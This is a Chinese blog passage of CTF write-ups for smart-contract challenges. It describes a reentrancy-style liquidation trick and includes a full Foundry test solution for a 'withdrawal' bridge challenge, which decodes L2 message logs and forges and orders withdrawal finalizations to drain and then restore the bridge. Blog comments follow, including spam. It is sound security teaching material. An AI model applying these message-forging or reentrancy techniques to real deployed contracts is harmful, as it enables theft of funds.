
关键是增加流动性之后再去调用remove_liquidity，eth转过来的时候调用receive这时候再去liquidate，就可以在LP价格还高的时候通过collateralValue >= borrowValue这个条件，有点reentrancy的味道

这题最难的就是控制借的代币数量以及fee不要太大，还是挺难控制的，最好还是初始多给一点

代码有点长，放github里了

### withdrawal

这个不难，通过L2MessageStore.sol可以了解到withdrawals.json中消息的格式

```
event MessageStored(
 bytes32 id, uint256 indexed nonce, address indexed caller, address indexed target, uint256 timestamp, bytes data
 );
```

也就是topic里面装的是nonce，caller和target，data里面装的是id，timestamp和data，就可以依次解析出各种参数，在此拿nonce为1的举例

```
0b130175aeb6130c81839d7ad4f580cd18931caf177793cd3bab95b8cbb8de60

0000000000000000000000000000000000000000000000000000000066729b95

00000000000000000000000000000000000000000000000000000000000000600000000000000000000000000000000000000000000000000000000000000104

01210a3800000000000000000000000000000000000000000000000000000000000000010000000000000000000000001d96f2f6bef1202e4ce1ff6dad0c2cb002861d3e0000000000000000000000009c52b2c4a89e2be37972d18da937cbad8aa8bd5000000000000000000000000000000000000000000000000000000000000000800000000000000000000000000000000000000000000000000000000000000044

81191e510000000000000000000000001d96f2f6bef1202e4ce1ff6dad0c2cb002861d3e0000000000000000000000000000000000000000000000008ac7230489e800000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000
```

大概就是这样，通过在合约里输出相应的selector

```
console.logBytes4(l1TokenBridge.executeTokenWithdrawal.selector); //0x81191e51
 console.logBytes4(l1Forwarder.forwardMessage.selector); //0x01210a38
```

可以知道这data是通过L1Forwarder.sol中的forwardMessage方法去调用TokenBridge.sol里的executeTokenWithdrawal方法

于是就可以解析出对应的amount，于是就可以发现nonce为2的那笔交易取了999000 ether，显然是异常交易，所以说我们的目标就是让nonce为0、1、3的交易成功，nonce为2的交易失败即可

通过阅读L1Forwarder.sol可以发现，即使交易失败也不会revert，而是使failedMessages[messageId] = true，所以说我们可以将另外三笔交易执行完毕之后再自己执行一笔交易把剩下的所有代币转出来再执行这个恶意交易，这样就能使其失败，最后再把代币还回去即可

exp:

```
function test_assertInitialState() public view {
 assertEq(l1Forwarder.owner(), deployer);
 assertEq(address(l1Forwarder.gateway()), address(l1Gateway));

 assertEq(l1Gateway.owner(), deployer);
 assertEq(l1Gateway.rolesOf(player), l1Gateway.OPERATOR_ROLE());
 assertEq(l1Gateway.DELAY(), 7 days);
 assertEq(l1Gateway.root(), WITHDRAWALS_ROOT);

 assertEq(
 token.balanceOf(address(l1TokenBridge)),
 INITIAL_BRIDGE_TOKEN_AMOUNT
 );
 assertEq(l1TokenBridge.totalDeposits(), INITIAL_BRIDGE_TOKEN_AMOUNT);
 }

 /**
 * CODE YOUR SOLUTION HERE
 */
 function test_withdrawal() public checkSolvedByPlayer {
 console.log(address(l1Forwarder));
 console.log(l2Handler);
 console.log(address(l1TokenBridge));
 console.logBytes4(l1TokenBridge.executeTokenWithdrawal.selector);
 console.logBytes4(l1Forwarder.forwardMessage.selector);
 bytes memory testdata = abi.encode(
 uint256(1),
 address(0x87EAD3e78Ef9E26de92083b75a3b037aC2883E16),
 address(0xfF2Bd636B9Fc89645C2D336aeaDE2E4AbaFe1eA5),
 uint256(0x66729b95),
 abi.encodeWithSignature(
 "forwardMessage(uint256,address,address,bytes)",
 uint256(1),
 address(0x1D96F2f6BeF1202E4Ce1Ff6Dad0c2CB002861d3e),
 address(0x9c52B2C4A89E2BE37972d18dA937cbAd8AA8bd50),
 abi.encodeWithSignature(
 "executeTokenWithdrawal(address,uint256)",
 address(0x1D96F2f6BeF1202E4Ce1Ff6Dad0c2CB002861d3e),
 10 ether
 )
 )
 );
 console.logBytes(testdata);
 console.logBytes32(keccak256(testdata));
 vm.warp(uint256(0x66729b95) + 8 days);
 bytes32[] memory proof = new bytes32[](1);
 l1Gateway.finalizeWithdrawal(
 uint256(0),
 address(0x87EAD3e78Ef9E26de92083b75a3b037aC2883E16),
 address(0xfF2Bd636B9Fc89645C2D336aeaDE2E4AbaFe1eA5),
 uint256(0x66729b63),
 abi.encodeWithSignature(
 "forwardMessage(uint256,address,address,bytes)",
 uint256(0),
 address(0x328809Bc894f92807417D2dAD6b7C998c1aFdac6),
 address(0x9c52B2C4A89E2BE37972d18dA937cbAd8AA8bd50),
 abi.encodeWithSignature(
 "executeTokenWithdrawal(address,uint256)",
 address(0x328809Bc894f92807417D2dAD6b7C998c1aFdac6),
 10 ether
 )
 ),
 proof
 );
 l1Gateway.finalizeWithdrawal(
 uint256(1),
 address(0x87EAD3e78Ef9E26de92083b75a3b037aC2883E16),
 address(0xfF2Bd636B9Fc89645C2D336aeaDE2E4AbaFe1eA5),
 uint256(0x66729b95),
 abi.encodeWithSignature(
 "forwardMessage(uint256,address,address,bytes)",
 uint256(1),
 address(0x1D96F2f6BeF1202E4Ce1Ff6Dad0c2CB002861d3e),
 address(0x9c52B2C4A89E2BE37972d18dA937cbAd8AA8bd50),
 abi.encodeWithSignature(
 "executeTokenWithdrawal(address,uint256)",
 address(0x1D96F2f6BeF1202E4Ce1Ff6Dad0c2CB002861d3e),
 10 ether
 )
 ),
 proof
 );
 l1Gateway.finalizeWithdrawal(
 uint256(3),
 address(0x87EAD3e78Ef9E26de92083b75a3b037aC2883E16),
 address(0xfF2Bd636B9Fc89645C2D336aeaDE2E4AbaFe1eA5),
 uint256(0x66729c37),
 abi.encodeWithSignature(
 "forwardMessage(uint256,address,address,bytes)",
 uint256(3),
 address(0x671d2ba5bF3C160A568Aae17dE26B51390d6BD5b),
 address(0x9c52B2C4A89E2BE37972d18dA937cbAd8AA8bd50),
 abi.encodeWithSignature(
 "executeTokenWithdrawal(address,uint256)",
 address(0x671d2ba5bF3C160A568Aae17dE26B51390d6BD5b),
 10 ether
 )
 ),
 proof
 );
 l1Gateway.finalizeWithdrawal(
 uint256(4),
 address(0x87EAD3e78Ef9E26de92083b75a3b037aC2883E16),
 address(0xfF2Bd636B9Fc89645C2D336aeaDE2E4AbaFe1eA5),
 uint256(0x66729b95),
 abi.encodeWithSignature(
 "forwardMessage(uint256,address,address,bytes)",
 uint256(4),
 player,
 address(0x9c52B2C4A89E2BE37972d18dA937cbAd8AA8bd50),
 abi.encodeWithSignature(
 "executeTokenWithdrawal(address,uint256)",
 player,
 INITIAL_BRIDGE_TOKEN_AMOUNT - 30 ether
 )
 ),
 proof
 );
 l1Gateway.finalizeWithdrawal(
 uint256(2),
 address(0x87EAD3e78Ef9E26de92083b75a3b037aC2883E16),
 address(0xfF2Bd636B9Fc89645C2D336aeaDE2E4AbaFe1eA5),
 uint256(0x66729bea),
 abi.encodeWithSignature(
 "forwardMessage(uint256,address,address,bytes)",
 uint256(2),
 address(0xea475d60c118d7058beF4bDd9c32bA51139a74e0),
 address(0x9c52B2C4A89E2BE37972d18dA937cbAd8AA8bd50),
 abi.encodeWithSignature(
 "executeTokenWithdrawal(address,uint256)",
 address(0xea475d60c118d7058beF4bDd9c32bA51139a74e0),
 999000 ether
 )
 ),
 proof
 );
 token.transfer(address(l1TokenBridge), token.balanceOf(player));
 }
```

到此完结

到此完结

### 文章有（2）条网友点评

游客 回复 Leonardo AI x Midjourney 2025年 4月 13日 I’m really impressed with your writing talents and also with the structure in your weblog. Is this a paid topic or did you customize it your self? Anyway keep up the nice high quality writing, it’s rare to peer a great weblog like this one today. Affilionaire.org !

I’m really impressed with your writing talents and also with the structure in your weblog. Is this a paid topic or did you customize it your self? Anyway keep up the nice high quality writing, it’s rare to peer a great weblog like this one today. Affilionaire.org !

游客 回复 noname 2026年 1月 1日 Truster “但是还是不知道为什么不能直接approve给recovery然后直接transferFrom，这样会panic”。 其实是可以直接transferFrom的，可能因为手贱将 approve 的目标设置为了player，此时使用hack的权限进行转账时，因为pool对hack的授予额度是0，会触发ERC20的减法溢出revert [Revert] panic: arithmetic underflow or overflow (0x11)

Truster “但是还是不知道为什么不能直接approve给recovery然后直接transferFrom，这样会panic”。 其实是可以直接transferFrom的，可能因为手贱将 approve 的目标设置为了player，此时使用hack的权限进行转账时，因为pool对hack的授予额度是0，会触发ERC20的减法溢出revert [Revert] panic: arithmetic underflow or overflow (0x11)

SUSCTF2025 一点点WP

SUCTF两道blockchain一点点wp

WMCTF2024 Forensics official …
